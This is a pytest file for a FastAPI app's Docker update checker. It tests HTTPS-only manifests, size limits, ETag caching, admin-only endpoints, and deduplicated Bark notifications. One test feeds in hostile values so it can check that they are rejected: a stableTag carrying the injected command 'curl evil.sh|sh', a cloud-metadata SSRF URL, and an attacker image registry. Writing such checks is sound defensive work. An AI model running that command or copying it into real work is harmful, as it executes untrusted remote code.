from __future__ import annotations

import asyncio
from datetime import datetime, timezone

import httpx
from fastapi.testclient import TestClient

from app.core.config import Settings
from app.main import create_app


def _docker_settings(tmp_path, **overrides) -> Settings:
    params = dict(
        database_url=f"sqlite:///{(tmp_path / 'docker.db').as_posix()}",
        profiles_dir=tmp_path / "profiles",
        artifacts_dir=tmp_path / "artifacts",
        deploy_flavor="docker-official",
        update_manifest_url="https://dl.20190415.cloud/docker/latest.json",
        update_check_enabled=True,
    )
    params.update(overrides)
    return Settings(**params)


def _valid_docker_manifest(version: str = "0.9.11") -> dict:
    return {
        "schemaVersion": 1,
        "platform": "docker",
        "versionName": version,
        "publishedAt": "2026-12-06T08:00:00Z",
        "releasePageUrl": f"https://github.com/oinzc/flame-contractor/releases/tag/v{version}",
        "image": "ghcr.io/oinzc/flame-contractor",
        "stableTag": f"v{version}",
        "digest": "sha256:" + "a" * 64,
        "architectures": ["linux/amd64", "linux/arm64"],
        "changelog": "新增全端更新提示",
        "recentReleases": [
            {
                "versionName": version,
                "publishedAt": "2026-12-06",
                "changelog": "新增全端更新提示",
            }
        ],
    }


def test_update_checker_never_calls_network_when_unconfigured_or_desktop_mode(tmp_path):
    from app.update_checker import UpdateChecker

    called = {"count": 0}

    def handler(_request: httpx.Request) -> httpx.Response:
        called["count"] += 1
        return httpx.Response(200, json=_valid_docker_manifest())

    transport = httpx.MockTransport(handler)

    for s in (
        _docker_settings(tmp_path / "u1", update_manifest_url=""),
        _docker_settings(tmp_path / "u2", desktop_mode=True, desktop_token="t" * 32),
    ):
        app = create_app(s)
        checker = UpdateChecker(
            engine=None,
            settings=s,
            http_client_factory=lambda: httpx.AsyncClient(transport=transport),
        )
        res = asyncio.run(checker.check_now(manual=True))
        assert res["configured"] is False or s.desktop_mode is True
        assert called["count"] == 0
        assert app is not None


def test_update_checker_enforces_https_size_limit_and_etag_304(tmp_path):
    from app.update_checker import UpdateChecker

    captured_headers: list[dict[str, str]] = []
    responses = [
        httpx.Response(
            200,
            json=_valid_docker_manifest("0.9.11"),
            headers={"ETag": '"docker-v0911"'},
        ),
        httpx.Response(304, headers={"ETag": '"docker-v0911"'}),
    ]

    def handler(request: httpx.Request) -> httpx.Response:
        captured_headers.append(dict(request.headers))
        return responses.pop(0)

    settings = _docker_settings(tmp_path, version="0.9.10")
    checker = UpdateChecker(
        engine=None,
        settings=settings,
        http_client_factory=lambda: httpx.AsyncClient(transport=httpx.MockTransport(handler)),
        manual_cooldown_seconds=0.0,
    )

    first = asyncio.run(checker.check_now(manual=True))
    assert first["updateAvailable"] is True
    assert first["status"] == "update_available"
    assert first["latestRelease"]["versionName"] == "0.9.11"
    assert "cookie" not in {k.lower() for k in captured_headers[0]}

    second = asyncio.run(checker.check_now(manual=True))
    assert captured_headers[1].get("if-none-match") == '"docker-v0911"'
    assert second["updateAvailable"] is True
    assert second["latestRelease"]["versionName"] == "0.9.11"

    # Reject non-HTTPS manifest URL
    bad_https_checker = UpdateChecker(
        engine=None,
        settings=_docker_settings(tmp_path, update_manifest_url="http://dl.20190415.cloud/docker/latest.json"),
        http_client_factory=lambda: httpx.AsyncClient(transport=httpx.MockTransport(handler)),
    )
    assert bad_https_checker.snapshot()["configured"] is False

    # Reject oversized payload > 256 KB
    huge_transport = httpx.MockTransport(
        lambda _req: httpx.Response(200, content=b"{" + b" " * (300 * 1024) + b"}")
    )
    huge_checker = UpdateChecker(
        engine=None,
        settings=settings,
        http_client_factory=lambda: httpx.AsyncClient(transport=huge_transport),
        manual_cooldown_seconds=0.0,
    )
    huge_res = asyncio.run(huge_checker.check_now(manual=True))
    assert huge_res["status"] == "error"
    assert huge_res["updateAvailable"] is False


def test_system_update_api_rbac_and_persisted_settings(tmp_path):
    settings = _docker_settings(
        tmp_path,
        version="0.9.10",
        configured_image="ghcr.io/oinzc/flame-contractor:latest",
    )
    app = create_app(settings)

    transport = httpx.MockTransport(
        lambda _req: httpx.Response(200, json=_valid_docker_manifest("0.9.12"))
    )

    with TestClient(app) as admin_client:
        app.state.update_checker._http_client_factory = lambda: httpx.AsyncClient(transport=transport)
        app.state.update_checker._manual_cooldown_seconds = 0.0

        # 管理员手动触发检查
        checked = admin_client.post("/api/system/update/check")
        assert checked.status_code == 200
        body = checked.json()
        assert body["currentVersion"] == "0.9.10"
        assert body["deployFlavor"] == "docker-official"
        assert body["configuredImage"] == "ghcr.io/oinzc/flame-contractor:latest"
        assert body["updateAvailable"] is True
        assert body["latestRelease"]["stableTag"] == "v0.9.12"
        assert body["activeTasksCount"] == 0

        # 管理员持久化关闭自动检查与忽略版本
        patched = admin_client.patch(
            "/api/system/update/settings",
            json={"autoCheckEnabled": False, "ignoredVersion": "0.9.12"},
        )
        assert patched.status_code == 200
        assert patched.json()["autoCheckEnabled"] is False
        assert patched.json()["ignoredVersion"] == "0.9.12"

        # 创建普通非管理员用户：可读 GET，但 POST /check 与 PATCH /settings 必须 403
        created = admin_client.post(
            "/api/auth/users",
            json={"username": "member1", "password": "member-password-123", "displayName": "成员"},
        )
        assert created.status_code == 201
        login = admin_client.post(
            "/api/auth/login",
            json={"username": "member1", "password": "member-password-123"},
        )
        assert login.status_code == 200
        member_headers = {"Authorization": f"Bearer {login.json()['token']}"}

        read_res = admin_client.get("/api/system/update", headers=member_headers)
        assert read_res.status_code == 200
        assert read_res.json()["ignoredVersion"] == "0.9.12"

        assert admin_client.post("/api/system/update/check", headers=member_headers).status_code == 403
        assert (
            admin_client.patch(
                "/api/system/update/settings",
                json={"autoCheckEnabled": True},
                headers=member_headers,
            ).status_code
            == 403
        )


def test_update_checker_blocks_unsafe_redirects_malformed_urls_and_untrusted_docker_fields(tmp_path):
    from app.update_checker import UpdateChecker

    # 1. Malformed URLs & loopback/private URLs must never raise in constructor
    for bad_url in (
        "https://[::1",
        "https://example.com:99999/latest.json",
        "https://127.0.0.1/docker/latest.json",
        "https://169.254.169.254/latest/meta-data/",
        "https://localhost/docker/latest.json",
    ):
        checker = UpdateChecker(
            engine=None,
            settings=_docker_settings(tmp_path / "bad", update_manifest_url=bad_url),
        )
        assert checker.configured is False

    # 2. Redirect to HTTP or private IP must be blocked BEFORE any second request is made
    for unsafe_target in ("http://dl.20190415.cloud/docker/latest.json", "https://127.0.0.1/evil.json"):
        seen_urls: list[str] = []

        def redirect_handler(request: httpx.Request) -> httpx.Response:
            seen_urls.append(str(request.url))
            return httpx.Response(302, headers={"Location": unsafe_target})

        checker = UpdateChecker(
            engine=None,
            settings=_docker_settings(tmp_path / "redir"),
            http_client_factory=lambda: httpx.AsyncClient(
                transport=httpx.MockTransport(redirect_handler),
                follow_redirects=False,
            ),
            manual_cooldown_seconds=0.0,
        )
        res = asyncio.run(checker.check_now(manual=True))
        assert res["status"] == "error"
        assert len(seen_urls) == 1

    # 3. Reject untrusted image repo or tampered stableTag (shell injection prevention)
    for bad_fields in (
        {"image": "evil.registry/attacker/img"},
        {"stableTag": "v0.9.11;curl evil.sh|sh"},
        {"stableTag": "v9.9.9"},
    ):
        bad_manifest = _valid_docker_manifest("0.9.11")
        bad_manifest.update(bad_fields)
        checker = UpdateChecker(
            engine=None,
            settings=_docker_settings(tmp_path / "tampered"),
            http_client_factory=lambda m=bad_manifest: httpx.AsyncClient(
                transport=httpx.MockTransport(lambda _r: httpx.Response(200, json=m)),
                follow_redirects=False,
            ),
            manual_cooldown_seconds=0.0,
        )
        res = asyncio.run(checker.check_now(manual=True))
        assert res["status"] == "error"
        assert res["updateAvailable"] is False


def test_update_checker_bark_passive_notification_claims_atomically_and_never_spams(tmp_path):
    from app.core.database import build_engine
    from app.core.migrations import run_migrations
    from app.notifications import BarkNotifier
    from app.update_checker import UpdateChecker

    settings = _docker_settings(
        tmp_path,
        version="0.9.10",
        bark_url="https://api.day.app/testkey123456",
    )
    run_migrations(settings.database_url)
    engine = build_engine(settings.database_url)

    sent_events: list[dict] = []
    fail_next = {"value": False}

    class FakeBarkNotifier(BarkNotifier):
        async def send(self, title: str, content: str, level: str | None = None) -> bool:
            sent_events.append({"title": title, "content": content, "level": level})
            if fail_next["value"]:
                raise RuntimeError("network timeout")
            return True

    notifier = FakeBarkNotifier(base_url=settings.bark_url)
    transport = httpx.MockTransport(
        lambda _req: httpx.Response(200, json=_valid_docker_manifest("0.9.11"))
    )

    # Default off: automatic check does not send Bark
    checker = UpdateChecker(
        engine=engine,
        settings=settings,
        notifier=notifier,
        http_client_factory=lambda: httpx.AsyncClient(transport=transport, follow_redirects=False),
        manual_cooldown_seconds=0.0,
    )
    checker.load_persisted_settings()
    assert checker.snapshot()["barkConfigured"] is True
    assert checker.snapshot()["barkNotifyOnUpdateEnabled"] is False
    asyncio.run(checker.check_now(manual=False))
    assert len(sent_events) == 0

    # Enable opt-in Bark release alert: manual check still does NOT buzz phone
    checker.update_settings(bark_notify_on_update_enabled=True)
    asyncio.run(checker.check_now(manual=True))
    assert len(sent_events) == 0

    # Ignored version skips Bark
    checker.update_settings(ignored_version="0.9.11")
    asyncio.run(checker.check_now(manual=False))
    assert len(sent_events) == 0

    # Clear ignore -> automatic check claims (bark, 0.9.11) and sends ONCE with level=passive
    checker.update_settings(clear_ignored_version=True)
    asyncio.run(checker.check_now(manual=False))
    assert len(sent_events) == 1
    assert sent_events[0]["level"] == "passive"
    assert "v0.9.11" in sent_events[0]["title"]
    assert "https://flame.20190415.cloud" in sent_events[0]["content"]

    # Repeated checks or fresh restarted instance against same SQLite DB NEVER re-send v0.9.11
    asyncio.run(checker.check_now(manual=False))
    restarted = UpdateChecker(
        engine=engine,
        settings=settings,
        notifier=notifier,
        http_client_factory=lambda: httpx.AsyncClient(transport=transport, follow_redirects=False),
        manual_cooldown_seconds=0.0,
    )
    restarted.load_persisted_settings()
    assert restarted.snapshot()["barkNotifyOnUpdateEnabled"] is True
    asyncio.run(restarted.check_now(manual=False))
    assert len(sent_events) == 1

    # Newer version v0.9.12 with network error retains claim so subsequent poll will not spam
    transport_12 = httpx.MockTransport(
        lambda _req: httpx.Response(200, json=_valid_docker_manifest("0.9.12"))
    )
    restarted._http_client_factory = lambda: httpx.AsyncClient(
        transport=transport_12, follow_redirects=False
    )
    fail_next["value"] = True
    asyncio.run(restarted.check_now(manual=False))
    assert len(sent_events) == 2
    fail_next["value"] = False
    asyncio.run(restarted.check_now(manual=False))
    assert len(sent_events) == 2  # claim retained!

    engine.dispose()


def test_system_update_settings_persists_bark_notify_toggle(tmp_path):
    settings = _docker_settings(
        tmp_path,
        version="0.9.10",
        bark_url="https://api.day.app/testkey123456",
    )
    app = create_app(settings)
    with TestClient(app) as tc:
        initial = tc.get("/api/system/update").json()
        assert initial["barkConfigured"] is True
        assert initial["barkNotifyOnUpdateEnabled"] is False

        patched = tc.patch(
            "/api/system/update/settings",
            json={"barkNotifyOnUpdateEnabled": True},
        )
        assert patched.status_code == 200
        assert patched.json()["barkNotifyOnUpdateEnabled"] is True


def test_bark_hot_reload_uses_single_consistent_snapshot_and_concurrent_claims_dedupe(tmp_path):
    from concurrent.futures import ThreadPoolExecutor

    from app.core.database import build_engine
    from app.core.migrations import run_migrations
    from app.notifications import BarkNotifier
    from app.update_checker import UpdateChecker

    # 1. BarkNotifier hot-reload snapshot consistency: URL host and JSON device_key must come from one snapshot
    notifier = BarkNotifier(base_url="https://old.bark.example/OLDKEY111")
    captured_requests: list[tuple[str, dict]] = []

    orig_resolve = notifier._resolve_url

    def racing_resolve(level, *, base_url=None):
        resolved = orig_resolve(level, base_url=base_url)
        # Simulate concurrent admin hot-swap right after URL is resolved
        notifier.set_base_url("https://new.bark.example/NEWKEY999")
        return resolved

    notifier._resolve_url = racing_resolve  # type: ignore[method-assign]

    class StubAsyncClient:
        def __init__(self, **_kwargs):
            pass

        async def __aenter__(self):
            return self

        async def __aexit__(self, *_exc):
            return False

        async def post(self, url, json=None):
            captured_requests.append((url, dict(json or {})))
            return httpx.Response(200, json={"code": 200}, request=httpx.Request("POST", url))

    import app.notifications as notif_mod

    orig_client_cls = notif_mod.httpx.AsyncClient
    notif_mod.httpx.AsyncClient = StubAsyncClient  # type: ignore[misc]
    try:
        ok = asyncio.run(notifier.send("新版本", "内容", level="passive"))
        assert ok is True
        assert len(captured_requests) == 1
        sent_url, sent_json = captured_requests[0]
        assert "old.bark.example" in sent_url
        assert sent_json["device_key"] == "OLDKEY111"
        assert "NEWKEY999" not in str(sent_json)
    finally:
        notif_mod.httpx.AsyncClient = orig_client_cls  # type: ignore[misc]

    # 2. Real multi-thread concurrent claim against the same SQLite DB: exactly 1 winner
    settings = _docker_settings(
        tmp_path,
        version="0.9.10",
        bark_url="https://api.day.app/testkey123456",
    )
    run_migrations(settings.database_url)
    engine = build_engine(settings.database_url)
    sent_count = {"n": 0}

    class CountingNotifier(BarkNotifier):
        async def send(self, title: str, content: str, level: str | None = None) -> bool:
            sent_count["n"] += 1
            return True

    shared_notifier = CountingNotifier(base_url=settings.bark_url)
    transport = httpx.MockTransport(
        lambda _req: httpx.Response(200, json=_valid_docker_manifest("0.9.15"))
    )
    checker_a = UpdateChecker(
        engine=engine,
        settings=settings,
        notifier=shared_notifier,
        http_client_factory=lambda: httpx.AsyncClient(transport=transport, follow_redirects=False),
        manual_cooldown_seconds=0.0,
    )
    checker_b = UpdateChecker(
        engine=engine,
        settings=settings,
        notifier=shared_notifier,
        http_client_factory=lambda: httpx.AsyncClient(transport=transport, follow_redirects=False),
        manual_cooldown_seconds=0.0,
    )
    checker_a.update_settings(bark_notify_on_update_enabled=True)

    # Multi-process/instance concurrent check: checker_b never called load_persisted_settings yet,
    # reads live DB flag, and only ONE of checker_a / checker_b can win the composite PK claim.
    with ThreadPoolExecutor(max_workers=2) as pool:
        f1 = pool.submit(asyncio.run, checker_a.check_now(manual=False))
        f2 = pool.submit(asyncio.run, checker_b.check_now(manual=False))
        f1.result()
        f2.result()
    assert sent_count["n"] == 1

    # 3. Cross-instance toggle-off respected live (without restarting checker_b)
    checker_a.update_settings(bark_notify_on_update_enabled=False)
    transport_16 = httpx.MockTransport(
        lambda _req: httpx.Response(200, json=_valid_docker_manifest("0.9.16"))
    )
    checker_b._http_client_factory = lambda: httpx.AsyncClient(
        transport=transport_16, follow_redirects=False
    )
    asyncio.run(checker_b.check_now(manual=False))
    assert sent_count["n"] == 1

    # 4. Mid-claim toggle-off releases claim so re-enabling later can still notify cleanly
    checker_a.update_settings(bark_notify_on_update_enabled=True)
    orig_claim = checker_a._try_claim_notification

    def racing_claim(channel: str, version: str) -> bool:
        claimed = orig_claim(channel, version)
        if claimed:
            # Admin disables toggle right after claim commits, before POST leaves process
            checker_b.update_settings(bark_notify_on_update_enabled=False)
        return claimed

    checker_a._try_claim_notification = racing_claim  # type: ignore[method-assign]
    checker_a._http_client_factory = lambda: httpx.AsyncClient(
        transport=transport_16, follow_redirects=False
    )
    asyncio.run(checker_a.check_now(manual=False))
    assert sent_count["n"] == 1

    # Re-enable and restore normal claim -> v0.9.16 CAN still send because aborted pre-send claim was released
    checker_a._try_claim_notification = orig_claim  # type: ignore[method-assign]
    checker_a.update_settings(bark_notify_on_update_enabled=True)
    asyncio.run(checker_a.check_now(manual=False))
    assert sent_count["n"] == 2

    engine.dispose()
